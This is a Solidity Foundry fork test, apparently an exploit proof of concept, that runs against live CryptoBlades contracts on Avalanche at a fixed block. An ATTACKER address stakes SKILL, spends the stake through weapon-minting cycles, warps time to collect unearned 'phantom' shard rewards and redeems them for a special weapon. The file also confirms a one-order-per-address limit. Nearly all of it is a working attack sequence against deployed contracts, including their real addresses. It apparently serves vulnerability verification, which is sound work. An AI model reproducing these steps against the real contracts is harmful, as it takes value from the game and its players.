// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function prank(address msgSender, address txOrigin) external;
    function roll(uint256 newHeight) external;
    function warp(uint256 newTimestamp) external;
    function envString(string calldata name) external view returns (string memory);
    function toString(uint256 value) external pure returns (string memory);
    function writeFile(string calldata path, string calldata data) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IStaking {
    function stake(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function minimumStakeAmount() external view returns (uint256);
    function minimumStakeTime() external view returns (uint256);
    function periodFinish() external view returns (uint256);
    function paused() external view returns (bool);
    function failsafeModeActive() external view returns (bool);
}

interface IGame {
    function generateWeaponSeedUsingStakedSkill(uint32 quantity, uint8 chosenElement, uint256 eventId) external;
    function mintWeapon() external;
    function getMintWeaponFee() external view returns (int128);
    function usdToSkill(int128 usdAmount) external view returns (uint256);
}

interface ISpecialWeaponsManager {
    function getUserShardsRewards(address user) external view returns (uint256);
    function claimShardRewards(uint256 eventId, uint256 amount) external;
    function orderSpecialWeaponWithShards(uint256 eventId, uint256 orderOption) external;
    function forgeSpecialWeapon(uint256 eventId) external;
    function userEventShardSupply(address user, uint256 eventId) external view returns (uint256);
    function userOrderOptionForEvent(address user, uint256 eventId) external view returns (uint256);
    function userForgedAtEvent(address user, uint256 eventId) external view returns (bool);
    function eventCount() external view returns (uint256);
    function getEventInfo(uint256 eventId) external view returns (string memory, uint8, uint256, uint256, uint256);
    function vars(uint256) external view returns (uint256);
}

interface IWeapons {
    function balanceOf(address owner) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getWeaponType(uint256 id) external view returns (uint24);
    function getStars(uint256 id) external view returns (uint8);
}

/// @notice Fresh-pin fork verification for EX-306 at Avalanche block 104415600.
/// This is a read-only/fork test; it broadcasts nothing. The SKILL funding uses a fork cheat
/// (vm.prank(SKILL)) only to exercise the deployed path; real acquisition is assessed in
/// evidence/dex_liquidity.json (Pangolin SKILL/USDT.e pair is the only real pool).
contract CryptoBladesFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CONSOLE = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant SKILL = 0x483416eB3aFA601B9C6385f63CeC0C82B6aBf1fb;
    address constant GAME = 0x46419526a59ec1d73b72620ae16da091bE8486bd;
    address constant STAKING = 0xE8f14F0a5a5f059ae060664e0f165B7e5A52e4e5;
    address constant SWM = 0x7825D5dA2Ce0dcA8733e40685a01Bd2eD90FC800;
    address constant WEAPONS = 0xe8f172B51186A4c8127D5eE05617dCA6aAf478fE;
    address constant ATTACKER = address(0xBEEF);
    address constant FRESH = address(0xCAFE);
    uint256 constant EVENT_ID = 10;
    uint256 constant CYCLES = 4;

    IERC20 constant skill = IERC20(SKILL);
    IStaking constant staking = IStaking(STAKING);
    IGame constant game = IGame(GAME);
    ISpecialWeaponsManager constant swm = ISpecialWeaponsManager(SWM);
    IWeapons constant weapons = IWeapons(WEAPONS);

    function _log(string memory s) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function _logUint(string memory key, uint256 v) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,uint256)", key, v));
        ok;
    }

    function setUp() public {
        vm.createSelectFork(vm.envString("AV_RPC"), 104415600);
    }

    function test_fresh_pin_bug_and_limit_one() public {
        _logUint("pin_block", block.number);
        _logUint("pin_timestamp", block.timestamp);
        require(staking.paused() == false, "staking paused");
        require(staking.failsafeModeActive() == false, "failsafe active");
        (string memory evName, uint8 elem, uint256 endTime, uint256 supply, uint256 orderedBefore) =
            swm.getEventInfo(EVENT_ID);
        _log(evName);
        _logUint("event_element", elem);
        _logUint("event_endTime", endTime);
        _logUint("event_supply_unlimited_if_0", supply);
        _logUint("event_ordered_before", orderedBefore);
        _logUint("vars_1_low", swm.vars(1));
        _logUint("vars_2_med", swm.vars(2));
        _logUint("vars_3_high", swm.vars(3));
        _logUint("vars_11_daily_shards_per_skill", swm.vars(11));
        _logUint("negative_control_fresh_rewards", swm.getUserShardsRewards(FRESH));

        // Roll back a little so SafeRandoms blockhash(block.number-1) is a real historical hash.
        vm.roll(block.number - 50);

        uint256 unitCost = game.usdToSkill(game.getMintWeaponFee());
        uint256 cycleCost = unitCost * 16;
        uint256 stakeAmt = cycleCost * CYCLES + 0.18 ether;
        _logUint("unit_cost_skill_wei", unitCost);
        _logUint("cycle_cost_skill_wei", cycleCost);
        _logUint("stake_amount_wei", stakeAmt);
        _logUint("skill_contract_self_balance_before", skill.balanceOf(SKILL));

        // Fork-only funding cheat to exercise the live path (not an acquisition route).
        vm.prank(SKILL);
        require(skill.transfer(ATTACKER, stakeAmt), "fork fund failed");

        vm.prank(ATTACKER, ATTACKER);
        require(skill.approve(STAKING, type(uint256).max), "approve failed");
        vm.prank(ATTACKER, ATTACKER);
        staking.stake(stakeAmt);
        _logUint("staked_after_stake", staking.balanceOf(ATTACKER));
        _logUint("shards_after_stake", swm.getUserShardsRewards(ATTACKER));

        for (uint256 i = 0; i < CYCLES; i++) {
            vm.roll(block.number + 1);
            vm.prank(ATTACKER, ATTACKER);
            game.generateWeaponSeedUsingStakedSkill(10, 0, 0);
            vm.roll(block.number + 1);
            vm.prank(ATTACKER, ATTACKER);
            game.mintWeapon();
        }
        uint256 residual = staking.balanceOf(ATTACKER);
        uint256 weaponsFromMints = weapons.balanceOf(ATTACKER);
        _logUint("residual_stake_wei", residual);
        _logUint("weapons_from_4_cycles", weaponsFromMints);
        require(residual < 0.2 ether, "residual too high");
        require(weaponsFromMints == CYCLES * 10, "weapon count mismatch");

        vm.warp(block.timestamp + 360 days + 1 hours);
        uint256 phantomRewards = swm.getUserShardsRewards(ATTACKER);
        _logUint("phantom_shards_after_360d1h_wei", phantomRewards);
        uint256 honestRewards = (residual * swm.vars(11) * (360 days + 1 hours)) / (1 days) / 1e18;
        _logUint("honest_shards_from_residual_wei", honestRewards);
        require(phantomRewards >= 300 ether, "phantom shards < 300");

        vm.prank(ATTACKER, ATTACKER);
        swm.claimShardRewards(EVENT_ID, 300);
        _logUint("event_shards_after_claim", swm.userEventShardSupply(ATTACKER, EVENT_ID));
        vm.prank(ATTACKER, ATTACKER);
        swm.orderSpecialWeaponWithShards(EVENT_ID, 3);
        vm.roll(block.number + 1);
        vm.prank(ATTACKER, ATTACKER);
        swm.forgeSpecialWeapon(EVENT_ID);
        _logUint("weapons_after_special", weapons.balanceOf(ATTACKER));
        _logUint("user_order_option", swm.userOrderOptionForEvent(ATTACKER, EVENT_ID));
        _logUint("user_forged_flag", swm.userForgedAtEvent(ATTACKER, EVENT_ID) ? 1 : 0);
        (,,, , uint256 orderedAfter) = swm.getEventInfo(EVENT_ID);
        _logUint("event_ordered_after", orderedAfter);
        require(swm.userForgedAtEvent(ATTACKER, EVENT_ID), "not forged");
        require(weapons.balanceOf(ATTACKER) == weaponsFromMints + 1, "special weapon not minted");

        // Dossier claim "repeat claim/order/forge indefinitely" is false per address:
        // orderSpecialWeaponWithShards enforces userOrderOptionForEvent[msg.sender][eventId] == 0.
        vm.prank(ATTACKER, ATTACKER);
        (bool ok, bytes memory ret) = SWM.call(
            abi.encodeWithSignature("orderSpecialWeaponWithShards(uint256,uint256)", EVENT_ID, 3)
        );
        _logUint("second_order_success_expected_0", ok ? 1 : 0);
        _logUint("second_order_revert_len", ret.length);
        require(!ok, "limit-one did not hold");

        vm.warp(block.timestamp + 1 days);
        _logUint("shards_after_one_more_day_wei", swm.getUserShardsRewards(ATTACKER));
        _logUint("weapons_final", weapons.balanceOf(ATTACKER));
    }
}
